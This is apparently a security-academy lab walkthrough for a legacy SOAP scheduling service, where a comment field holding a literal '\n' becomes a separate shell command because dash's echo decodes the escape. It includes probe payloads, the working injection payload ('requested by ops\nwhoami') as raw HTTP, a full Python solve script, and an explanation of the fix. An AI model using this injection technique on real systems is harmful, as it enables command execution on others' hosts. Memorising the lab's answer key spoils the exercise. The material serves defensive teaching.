# Walkthrough — Legacy agent service: a schedule comment that dash's echo rewrites

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/AgentSchedules` ·
**Worker:** `cron-agent-01` (Debian, `/bin/sh` = dash)

**Very Hard — the rules this lab meets:** *a quirk to identify first* (dash's `echo` builtin decodes backslash
escapes in its arguments, even inside single quotes — found by sending a Windows path) and *layered defences* (a
strict note filter: no quotes, no shell characters, one line, 120 characters; single quotes around the note in
the command; a schedule that is only run later, by a separate operation).

## 1. Read the WSDL

1. Copy your API key from **Developers** and fetch the WSDL:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/AgentSchedules?wsdl"
   ```

   - "A schedule is a small file on the agent: a header, an optional comment line for the operators and the
     check's command. The agent's cron runs it; RunScheduledCheck runs it once now.";
   - `ListChecks`, `ListSchedules`, `AddScheduledCheck(name, check, comment)`, `PreviewSchedule(name)` ("returns
     the lines of a schedule file as the agent wrote them") and `RunScheduledCheck(name)`;
   - `comment` is "a line for the operators, up to 120 characters, without quotes or shell characters. Windows
     paths are fine (C:\ProgramData\NexaOps\agent.conf)."

## 2. Use the service normally

2. A helper for the operations (the body is passed as the argument, in single quotes, so the shell leaves it
   alone):

   ```bash
   cron() {   # cron <operation> <body XML>
     curl -s -H 'Content-Type: text/xml; charset=utf-8' \
       -H "SOAPAction: \"urn:nexaops:agent:schedules:v1/$1\"" --data-binary @- "$NX/soap/AgentSchedules" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:schedules:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body>$2</soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   add() {      # add <name> <comment as XML text>
     cron AddScheduledCheck "<t:AddScheduledCheck><name>$1</name><check>disk-usage</check><comment>$2</comment></t:AddScheduledCheck>"
   }
   preview() { cron PreviewSchedule "<t:PreviewSchedule><name>$1</name></t:PreviewSchedule>"; }
   run() { cron RunScheduledCheck "<t:RunScheduledCheck><name>$1</name></t:RunScheduledCheck>"; }

   cron ListChecks '<t:ListChecks/>'          # disk-usage, load-average, clock
   cron ListSchedules '<t:ListSchedules/>'    # loadwatch (load-average), nightly-disk (disk-usage)
   preview loadwatch
   ```

   `loadwatch` is three lines:

   ```text
   # NexaOps scheduled check - written by cron-agent-01 for dana.whitfield
   # Requested by the Windows team for C:\ProgramData\NexaOps sync windows
   echo "load-average $(cut -d' ' -f1-3 /proc/loadavg)"
   ```

3. Add your own schedule and run it:

   ```bash
   add runner-disk 'Disk check for the runners (OPS-2301)'   # <status>scheduled</status><lines>3</lines>
   run runner-disk                                           # <exitCode>0</exitCode><output><item>disk-usage 1%</item></output>
   ```

## 3. Map the note rules

4. Shell characters in a note:

   ```bash
   add x 'x; whoami'
   add x '$(whoami)'
   add x "x' ; whoami '"
   add x 'x &gt; y'
   ```

   Every one gets a `soap:Client` fault: ``comment may not contain ; | & $ ` ' " < > or line breaks.`` — quotes,
   separators, substitution, redirection and new lines are all gone, and a note over 120 characters is refused
   too. What is still allowed: letters, digits, spaces, `( ) , . : - _ / # % + = * ? [ ] { } ~ !` — and the
   backslash, for the Windows paths the WSDL mentions.

5. The note is written into a file that sh runs later, but with no quote and no shell character, nothing in it
   can leave its line. Unless something rewrites it on the way.

## 4. Fingerprint the writer

6. Do what the Windows team does — write a path:

   ```bash
   add win-paths 'Sync from C:\new\data'     # <lines>4</lines>
   preview win-paths
   run win-paths
   ```

   Four lines, not three:

   ```text
   # NexaOps scheduled check - written by cron-agent-01 for marcus.chen
   # Sync from C:
   ew\data
   df -P . | awk 'NR==2 {print "disk-usage " $5}'
   ```

   and the run says `schedules/win-paths: 3: ewdata: not found` before the check's line. `\n` became a new
   line of the file, `\d` stayed as it was, and sh ran the new line as a command.

7. Confirm which escapes are decoded:

   ```bash
   add esc 'a\tb'       # PreviewSchedule shows "# a<TAB>b" - a real tab
   add esc 'a\cb'       # "# a" and the check's command on the same line: \c ends the output
   ```

   That is `echo` in dash (Debian's `/bin/sh`): POSIX leaves backslashes in `echo`'s arguments to the
   implementation, and dash's builtin decodes `\n`, `\t`, `\c`, `\\`, `\0nnn` and the rest. The agent writes the
   note line with something like `echo '# {comment}' >> schedules/{name}`. The single quotes hold — no character
   can get out of them — but `echo` itself rewrites the text inside them. bash's `echo` would have written the
   path unchanged.

## 5. Execute the objective

8. A note whose `\n` is followed by a command:

   ```bash
   add ops-review 'requested by ops\nwhoami'
   preview ops-review
   run ops-review
   ```

   The note is a backslash and an `n` — no line break, nothing the filter refuses. dash's `echo` writes it as two
   lines:

   ```text
   # NexaOps scheduled check - written by cron-agent-01 for marcus.chen
   # requested by ops
   whoami
   df -P . | awk 'NR==2 {print "disk-usage " $5}'
   ```

   and `RunScheduledCheck` returns `<output><item>svc-agent</item><item>disk-usage 1%</item></output>`. Any
   command made only of allowed characters works: `\nid`, `\nuname -a`, `\ncat /etc/hostname`.

The two requests as raw HTTP:

```http
POST /soap/AgentSchedules HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:schedules:v1/AddScheduledCheck"

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:schedules:v1">
  <soapenv:Header>
    <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
      <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
        <wsse:Password Type="PasswordText">nxo_live_...</wsse:Password></wsse:UsernameToken>
    </wsse:Security>
  </soapenv:Header>
  <soapenv:Body>
    <t:AddScheduledCheck><name>ops-review</name><check>disk-usage</check>
      <comment>requested by ops\nwhoami</comment></t:AddScheduledCheck>
  </soapenv:Body>
</soapenv:Envelope>
```

```http
POST /soap/AgentSchedules HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:schedules:v1/RunScheduledCheck"

<soapenv:Envelope …same header…>
  <soapenv:Body><t:RunScheduledCheck><name>ops-review</name></t:RunScheduledCheck></soapenv:Body>
</soapenv:Envelope>
```

## Why it works

The filter and the single quotes protect the note from the shell's *parser*, and they do: nothing in the note
is ever read as shell syntax while it is written. But the note is handed to a *command*, and that command has its
own rules for its arguments. dash's `echo` turns `\n` into a line break, so a note that is one line in the request
becomes two lines in a file — and the file is a script, run line by line by sh when the schedule runs. The filter
allows backslashes on purpose; on a bash-based agent the same note would have stayed one harmless line.

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `cron-agent-01` reports a `whoami` execution inside a `schedules.run` operation (a run of a
schedule, not the `AddScheduledCheck` call that wrote it) in vulnerable mode. Resetting the lab restores the two
seeded schedules.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (the reset restores the schedules).
2. `add runner-disk 'Disk check for the runners (OPS-2301)'` and `run runner-disk` still work, and the note rules
   are the same.
3. `add win-paths 'Sync from C:\new\data'` now writes three lines, the path exactly as sent;
   `add ops-review 'requested by ops\nwhoami'` writes the line `# requested by ops\nwhoami`, and running it
   prints only the disk usage.

## Why the fix works

```python
text = HEADER.format(user=ctx.user) + (f"# {comment}\n" if comment else "") + CHECKS[check][1] + "\n"
(_schedules(ctx) / name).write_text(text)
```

Python writes the file: the note is one literal line, backslashes and all, and no shell or `echo` sees it before
the schedule runs. Where a shell script must print user text, `printf '%s\n' "$note"` prints it unchanged; `echo`
never does so portably.

## Solution script

`solve.py` (in this lab's folder) does all of the above with the Python standard library:
`python3 solve.py --url http://127.0.0.1:8480`. It stops with exit status 1 as soon as a step is refused — for
example against the secure build, where the fingerprint finds no decoded escape.

```python
#!/usr/bin/env python3
"""Lab 49 solution: a schedule comment that dash's echo rewrites (\\n becomes a command line).

Signs in as marcus.chen, copies the API key from My account and calls the AgentSchedules SOAP service with a
WS-Security UsernameToken. It fingerprints the writer with a comment holding \\t (PreviewSchedule shows a real tab),
then adds a schedule whose comment is "requested by ops\\nwhoami" - backslash and n, no line break - and runs it once:
the line dash's echo wrote, whoami, runs. Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import http.cookiejar
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
NS = "urn:nexaops:agent:schedules:v1"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
FINGERPRINT = "probe a\\tb"                       # backslash and t
COMMENT = "requested by ops\\nwhoami"             # backslash and n


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def soap(self, operation, **fields):
        """Calls an operation with plain-text fields. Returns (response element, None) or (None, fault text)."""
        body = "".join(f"<{name}>{escape(text)}</{name}>" for name, text in fields.items())
        envelope = (f'<soapenv:Envelope xmlns:soapenv="{SOAP11}" xmlns:t="{NS}" xmlns:wsse="{WSSE}">'
                    f"<soapenv:Header><wsse:Security><wsse:UsernameToken><wsse:Username>{USER}</wsse:Username>"
                    f'<wsse:Password Type="PasswordText">{self.key}</wsse:Password></wsse:UsernameToken>'
                    f"</wsse:Security></soapenv:Header><soapenv:Body><t:{operation}>{body}</t:{operation}>"
                    f"</soapenv:Body></soapenv:Envelope>")
        request = urllib.request.Request(f"{self.url}/soap/AgentSchedules", data=envelope.encode(), method="POST",
                                         headers={"Content-Type": "text/xml; charset=utf-8",
                                                  "SOAPAction": f'"{NS}/{operation}"'})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                reply = response.read()
        except urllib.error.HTTPError as exc:
            reply = exc.read()
        root = ET.fromstring(reply)
        fault = root.find(f".//{{{SOAP11}}}Fault")
        if fault is not None:
            return None, fault.findtext("faultstring", "")
        return root.find(f"{{{SOAP11}}}Body")[0], None


def lines(element, name):
    return [item.text or "" for item in element.find(name)]


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    checks, fault = nx.soap("ListChecks")
    if fault:
        fail(f"ListChecks: {fault}")
    check = checks.find("checks")[0].findtext("name")
    print(f"[+] checks: {[item.findtext('name') for item in checks.find('checks')]}, using {check}")

    # 1. The comment rules, from the fault: no quotes, no shell characters, one line - backslashes are allowed.
    _, fault = nx.soap("AddScheduledCheck", name="ops-probe", check=check, comment="x; whoami")
    print(f"[+] comment 'x; whoami' -> {fault}")

    # 2. Fingerprint the writer: does a backslash escape survive, or does something decode it?
    _, fault = nx.soap("AddScheduledCheck", name="ops-probe", check=check, comment=FINGERPRINT)
    if fault:
        fail(f"AddScheduledCheck was refused: {fault}")
    preview, fault = nx.soap("PreviewSchedule", name="ops-probe")
    if fault:
        fail(f"PreviewSchedule: {fault}")
    written = lines(preview, "lines")
    print(f"[+] comment {FINGERPRINT!r} was written as {written[1]!r}")
    if "\t" not in written[1]:
        fail("the agent writes the comment literally: no backslash escape is decoded")

    # 3. dash's echo decodes \n too: the comment ends its line and whoami becomes the schedule's next line.
    added, fault = nx.soap("AddScheduledCheck", name="ops-review", check=check, comment=COMMENT)
    if fault:
        fail(f"AddScheduledCheck was refused: {fault}")
    preview, fault = nx.soap("PreviewSchedule", name="ops-review")
    if fault:
        fail(f"PreviewSchedule: {fault}")
    written = lines(preview, "lines")
    print(f"[+] ops-review ({added.findtext('lines')} lines):")
    for line in written:
        print(f"    {line}")
    if "whoami" not in written:
        fail("whoami is not a line of its own")

    # 4. Run the schedule once, as cron would.
    ran, fault = nx.soap("RunScheduledCheck", name="ops-review")
    if fault:
        fail(f"RunScheduledCheck was refused: {fault}")
    output = lines(ran, "output")
    print(f"[+] RunScheduledCheck ops-review -> exit {ran.findtext('exitCode')}:")
    for line in output:
        print(f"    {line}")
    if "svc-agent" not in output:
        fail("whoami did not run")
    print("[+] whoami ran on cron-agent-01 from a schedule comment — lab solved")


if __name__ == "__main__":
    main()
```
